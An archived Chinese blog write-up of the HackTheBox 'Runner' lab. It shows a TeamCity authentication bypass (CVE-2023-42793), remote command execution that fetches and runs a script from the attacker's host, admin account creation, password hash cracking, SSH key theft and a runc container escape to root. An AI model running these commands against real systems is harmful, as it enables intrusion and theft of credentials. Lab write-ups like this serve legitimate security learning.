---
title: Machine - Runner
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/01/machine-runner
published_at: '2025-01-04'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- HackTheBox
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:2098cf72a597a8efc59dfcd393a04e9845fcf169cae604b1e4a37de6650d9922
---

> **原文标题**：Machine - Runner
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/01/machine-runner>
> **发布日期**：2025-01-04 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Runner

## 0x1 nmap

```bash
nmap -A -v -T5 10.129.230.247

PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 3e:ea:45:4b:c5:d1:6d:6f:e2:d4:d1:3b:0a:3d:a9:4f (ECDSA)
|_  256 64:cc:75:de:4a:e6:a5:b4:73:eb:3f:1b:cf:b4:e3:94 (ED25519)
80/tcp   open  http        nginx 1.18.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://runner.htb/
|_http-server-header: nginx/1.18.0 (Ubuntu)
8000/tcp open  nagios-nsca Nagios NSCA
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
Aggressive OS guesses: Linux 4.15 - 5.8 (95%), Linux 5.3 - 5.4 (95%), Linux 2.6.32 (95%), Linux 5.0 - 5.5 (95%), Linux 3.1 (95%), Linux 3.2 (95%), AXIS 210A or 211 Network Camera (Linux 2.6.17) (94%), ASUS RT-N56U WAP (Linux 3.4) (93%), Linux 3.16 (93%), Linux 5.0 (93%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 2.448 days (since Thu Jan  2 00:53:41 2025)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=263 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 3306/tcp)
HOP RTT       ADDRESS
1   462.72 ms 10.10.16.1
2   738.58 ms 10.129.230.247
```

然后加入 `hosts` 文件

```bash
┌──(z3n1th㉿HTB)-[~/Desktop/HackTheBox/Runner]
└─$ echo "10.129.230.247 runner.htb" | sudo tee -a /etc/hosts
10.129.230.247 runner.htb
```

## 0x2 Web-80

首先打开 80 端口查看,但是没发现有什么可以用的东西

![image.png](./images/01.webp)

于是那就枚举一下子域名

```bash
┌──(z3n1th㉿HTB)-[~/Desktop/HackTheBox/Runner]
└─$ ffuf -u "http://runner.htb" -H "Host: FUZZ.runner.htb" -w /usr/share/wordlists/SecLists/Discovery/DNS/bitquark-subdomains-top100000.txt -fs 154 -t 100

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://runner.htb
 :: Wordlist         : FUZZ: /usr/share/wordlists/SecLists/Discovery/DNS/bitquark-subdomains-top100000.txt
 :: Header           : Host: FUZZ.runner.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 100
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 154
________________________________________________

teamcity                [Status: 401, Size: 66, Words: 8, Lines: 2, Duration: 1146ms]
```

那就加入到 `hosts` 文件然后打开网站查看,然后看到了日期,于是去搜索相关的 `CVE` 可以发现有 `CVE-2024-27198`, `CVE-2023-42793` 两个 `CVE`,可以看这篇[文章](https://www.sonarsource.com/blog/teamcity-vulnerability/),可以发现有存在认证绕过从而导致 `RCE`,这篇[文章](https://attackerkb.com/topics/1XEEEkGHzt/cve-2023-42793/rapid7-analysis)有详细的分析

![image.png](./images/02.webp)

### 0xa Enable Debugging Mode

首先先用 `CURL` 请求一下 `REST API` 端点(发现可以拿到 `API Token`)

```bash
┌──(z3n1th㉿HTB)-[~/Desktop/HackTheBox/Runner]
└─$ curl -X POST http://teamcity.runner.htb/app/rest/users/id:1/tokens/RPC2
<?xml version="1.0" encoding="UTF-8" standalone="yes"?><token name="RPC2" creationTime="2025-01-04T04:11:03.759Z" value="eyJ0eXAiOiAiVENWMiJ9.QVpLNEN6T2Y2SmNJVkRKUHdrU3BMSkhBOXBV.ODFlMmZjMmMtOWNkYy00YzU4LTk2NDUtZjQyYWI3YmZlNDAx"/>
```

于是我们可以像上文一样去根据 `API Token` 然后去开启 `debugging mode`

```bash
┌──(z3n1th㉿HTB)-[~/Desktop/HackTheBox/Runner]
└─$ curl -v -H "Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.QVpLNEN6T2Y2SmNJVkRKUHdrU3BMSkhBOXBV.ODFlMmZjMmMtOWNkYy00YzU4LTk2NDUtZjQyYWI3YmZlNDAx" -X POST \
'http://teamcity.runner.htb/admin/dataDir.html?action=edit&fileName=config%2Finternal.properties&content=rest.debug.processes.enable=true'

┌──(z3n1th㉿HTB)-[~/Desktop/HackTheBox/Runner]
└─$ curl -H "Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.QVpLNEN6T2Y2SmNJVkRKUHdrU3BMSkhBOXBV.ODFlMmZjMmMtOWNkYy00YzU4LTk2NDUtZjQyYWI3YmZlNDAx" \
'http://teamcity.runner.htb/admin/admin.html?item=diagnostics&tab=dataDir&file=config/internal.properties'

┌──(z3n1th㉿HTB)-[~/Desktop/HackTheBox/Runner]
└─$ curl -H "Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.QVpLNEN6T2Y2SmNJVkRKUHdrU3BMSkhBOXBV.ODFlMmZjMmMtOWNkYy00YzU4LTk2NDUtZjQyYWI3YmZlNDAx" \
-X POST 'http://teamcity.runner.htb/app/rest/debug/processes?exePath=whoami'

StdOut:tcuser

StdErr:
Exit code: 0
Time: 37ms
```

然后这样子就可以用来反弹 `shell` 了(`curl` 文件然后 `bash` 执行就行)

```bash
└─$ curl -H "Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.QVpLNEN6T2Y2SmNJVkRKUHdrU3BMSkhBOXBV.ODFlMmZjMmMtOWNkYy00YzU4LTk2NDUtZjQyYWI3YmZlNDAx" \
-X POST 'http://teamcity.runner.htb/app/rest/debug/processes?exePath=curl&params=10.10.16.38/bash.sh&params=-o&params=/tmp/bash.sh'
StdOut:
StdErr:   % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed

  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
  0     0    0     0    0     0      0      0 --:--:-- --:--:-- --:--:--     0
100    53  100    53    0     0     38      0  0:00:01  0:00:01 --:--:--    38

Exit code: 0
Time: 1s,416ms

└─$ curl -H "Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.QVpLNEN6T2Y2SmNJVkRKUHdrU3BMSkhBOXBV.ODFlMmZjMmMtOWNkYy00YzU4LTk2NDUtZjQyYWI3YmZlNDAx" \
-X POST 'http://teamcity.runner.htb/app/rest/debug/processes?exePath=chmod&params=777&params=/tmp/bash.sh'
StdOut:
StdErr:
Exit code: 0
Time: 20ms

└─$ curl -H "Authorization: Bearer eyJ0eXAiOiAiVENWMiJ9.QVpLNEN6T2Y2SmNJVkRKUHdrU3BMSkhBOXBV.ODFlMmZjMmMtOWNkYy00YzU4LTk2NDUtZjQyYWI3YmZlNDAx" \
-X POST 'http://teamcity.runner.htb/app/rest/debug/processes?exePath=/tmp/bash.sh'
```

### 0xb Register Admin Account

这里也可以注册管理员然后进行登录
先用请求 xxx 绕过重定向

```
GET /xxx?jsp=/app/rest/users;.jsp HTTP/1.1
Host: teamcity.runner.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Connection: close
Cookie: TCSESSIONID=212349B9A28FEEEB0110FB2AE2A8CCA6; __test=1
Upgrade-Insecure-Requests: 1
```

![image.png](./images/03.webp)

然后可以选择注册一个管理员账号

```
POST /xxx?jsp=/app/rest/users;.jsp HTTP/1.1
Host: teamcity.runner.htb
Accept: */*
Content-Type: application/json
Content-Length: 118
Connection: close
{"username": "test", "password": "test", "email": "", "roles": {"role": [{"roleId": "SYSTEM_ADMIN", "scope": "g"}]}}
```

![image.png](./images/04.webp)

## 0x3 Shell as tcuser

明确的写出是在 `docker` 了,看得出这离 `user` 我们还需要横向,这里可以跑个 `linpeas` 看看有无什么信息,然后 `HTB` 打多就发现横向的话大抵是需要去找用户的账号密码,大概会在数据库或者日志

![image.png](./images/05.webp)

这里我看到了这个文件就去查看

![image.png](./images/06.webp)

```bash
tcuser@647a82f29ca0:/data/teamcity_server/datadir/system$ cat buildserver.log | grep "USER"
<r/datadir/system$ cat buildserver.log | grep "USER"
INSERT INTO USERS VALUES(1,'admin','$2a$07$neV5T/BlEDiMQUs.gM1p4uYl8xl8kvNUo4/8Aja2sAWHAQLWqufye','John','[email protected]',1735968868645,'BCRYPT')
```

然后发现只有 `admin` 的 `hash` (而这大抵是爆破不出来的),于是再次查看当前目录下的文件,发现有一个 `buildserver.data`,由于该文件是二进制文件(这里也没有 `strings`,于是就先把文件下载)

```bash
└─$ strings buildserver.data | grep -C 5 '\$2a\$'
admin:$2a$07$neV5T/BlEDiMQUs.gM1p4uYl8xl8kvNUo4/8Aja2sAWHAQLWqufye
matthew:$2a$07$q.m8WQP8niXODv55lJVovOmxGtg6K/YPHbD48/JQsdGLulmeVo.Em
```

爆破后可以得到 `matthew:piper123` (但是这里登录不了 `ssh`),于是就去寻找 `ssh` 的 `key`,这可以在 `/data/teamcity_server/datadir/config/projects/AllProjects/pluginData/ssh_keys` 找到,然后下载下来用来 `ssh` 连接 `john` 用户

## 0x4 Shell as john

然后就是先拿到 `user`

![image.png](./images/07.webp)

然后查看本地的 `hosts` 文件可以发现还有一个额外的域名

```bash
john@runner:~$ cat /etc/hosts
127.0.0.1 localhost
127.0.1.1 runner runner.htb teamcity.runner.htb portainer-administration.runner.htb

# The following lines are desirable for IPv6 capable hosts
::1     ip6-localhost ip6-loopback
fe00::0 ip6-localnet
ff00::0 ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
```

查看一开端口然后把他内网转发出来,然后查看 9000 端口发现是 `portainer.io`

```bash
john@runner:~$ netstat -antp
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:9000          0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:5005          0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:8111          0.0.0.0:*               LISTEN      -
tcp        0      0 127.0.0.1:9443          0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -
tcp        0     88 10.129.230.247:22       10.10.16.38:45932       ESTABLISHED -
tcp        0      1 10.129.230.247:37594    1.1.1.1:53              SYN_SENT    -
tcp6       0      0 :::8000                 :::*                    LISTEN      -
tcp6       0      0 :::80                   :::*                    LISTEN      -
tcp6       0      0 :::22                   :::*                    LISTEN      -

ssh -L 9443:localhost:9443 -L 9000:localhost:9000 -L 8000:localhost:8000 -L 8111:localhost:8111 -i id_rsa [email protected]
```

这里可以用 matthew 的账号密码登录

![image.png](./images/08.webp)

然后去搜索可以找到这篇文章

<https://nitroc.org/en/posts/cve-2024-21626-illustrated/>

根据文章是只需要设置 `working dir` 就可以提权了

![image.png](./images/09.webp)

![image.png](./images/10.webp)

`deploy` 完 `start container` 就行,然后进入 `console` 就可以任意修改文件同样修改 `/bin/bash` 为 4777,就可以得到 `root`的`shell` 了

Hashes

```
bash-5.1# cat /etc/shadow
root:$y$j9T$ANKO0Lgp1HOfm5nPIRoTX.$S4tkxOzaYLCUAy8deQR/4sayinxeXoQb.nGRDMGUa30:19788:0:99999:7:::
daemon:*:19405:0:99999:7:::
bin:*:19405:0:99999:7:::
sys:*:19405:0:99999:7:::
sync:*:19405:0:99999:7:::
games:*:19405:0:99999:7:::
man:*:19405:0:99999:7:::
lp:*:19405:0:99999:7:::
mail:*:19405:0:99999:7:::
news:*:19405:0:99999:7:::
uucp:*:19405:0:99999:7:::
proxy:*:19405:0:99999:7:::
www-data:*:19405:0:99999:7:::
backup:*:19405:0:99999:7:::
list:*:19405:0:99999:7:::
irc:*:19405:0:99999:7:::
gnats:*:19405:0:99999:7:::
nobody:*:19405:0:99999:7:::
_apt:*:19405:0:99999:7:::
systemd-network:*:19405:0:99999:7:::
systemd-resolve:*:19405:0:99999:7:::
messagebus:*:19405:0:99999:7:::
systemd-timesync:*:19405:0:99999:7:::
pollinate:*:19405:0:99999:7:::
sshd:*:19405:0:99999:7:::
syslog:*:19405:0:99999:7:::
uuidd:*:19405:0:99999:7:::
tcpdump:*:19405:0:99999:7:::
tss:*:19405:0:99999:7:::
landscape:*:19405:0:99999:7:::
fwupd-refresh:*:19405:0:99999:7:::
usbmux:*:19474:0:99999:7:::
lxd:!:19474::::::
matthew:$y$j9T$VcVx4oj6/0sr8ldYLVrdx1$xNznv.vvbyLEM8S6/YKAfPHP6hoYg3oD1MWRNovVlx/:19781:0:99999:7:::
john:$y$j9T$rpK6N7DunMYlKLZJcOzCY1$lcPx9lbvGZBnn7ip/qQDho2NCF/UsOmYc1P2Ve/y6F2:19781:0:99999:7:::
_laurel:!:19817::::::
```
